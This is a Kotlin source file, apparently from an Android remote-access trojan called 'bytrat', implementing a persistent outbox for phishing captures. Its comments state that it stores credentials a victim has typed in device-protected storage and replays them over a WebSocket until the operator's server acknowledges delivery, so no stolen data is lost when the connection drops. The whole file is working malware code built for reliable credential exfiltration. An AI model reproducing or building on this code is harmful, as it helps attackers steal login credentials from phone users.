package com.bytrat.core.bg

import android.content.Context
import com.bytrat.core.App

/**
 * Durable queue for `phish_data` submissions. The capture is persisted before
 * any socket write, so a dropped WebSocket (VPN handover, Doze, cell switch)
 * no longer loses credentials the victim already typed.
 *
 * Delivery is at-least-once: an entry is only acknowledged after the socket
 * that carried it stayed ONLINE for a short settle window (see
 * `WsClient.flushPhishOutbox`). If the socket dies first, the entry stays and
 * is replayed on the next open. Identical pending payloads are deduplicated by
 * [DurableOutbox.enqueue].
 */
object PhishOutbox {

    private const val PREFS = "phish_outbox"
    private const val KEY_PENDING = "pending_submissions"
    private const val KEY_LAST_ID = "last_id"

    @Volatile private var store: DurableOutbox? = null

    fun submit(context: Context, pkg: String, normalizedDataJson: String) {
        val envelope = "{\"type\":\"event\",\"event\":\"phish_data\"," +
            "\"pkg\":\"${pkg.esc()}\",\"data\":$normalizedDataJson}"
        enqueue(context, envelope)
        try {
            (context.applicationContext as? App)?.wsClient?.flushPhishOutbox()
        } catch (_: Exception) {
        }
    }

    fun enqueue(context: Context, envelope: String) {
        outbox(context).enqueue(envelope)
    }

    fun pending(context: Context): List<DurableOutbox.Entry> = outbox(context).pending()

    fun ack(context: Context, ids: Collection<Long>) = outbox(context).ack(ids)

    fun size(context: Context): Int = outbox(context).size()

    private fun outbox(context: Context): DurableOutbox {
        store?.let { return it }
        synchronized(this) {
            store?.let { return it }
            val prefs = context.applicationContext
                .createDeviceProtectedStorageContext()
                .getSharedPreferences(PREFS, Context.MODE_PRIVATE)
            val created = DurableOutbox(object : DurableOutbox.Storage {
                override fun read(): String? = prefs.getString(KEY_PENDING, null)
                override fun write(value: String?) {
                    prefs.edit().apply { if (value == null) remove(KEY_PENDING) else putString(KEY_PENDING, value) }
                        .commit()
                }
                override fun readLastId(): Long? = prefs.getLong(KEY_LAST_ID, 0L).takeIf { it > 0L }
                override fun writeLastId(id: Long) { prefs.edit().putLong(KEY_LAST_ID, id).apply() }
            })
            store = created
            return created
        }
    }

    private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
}
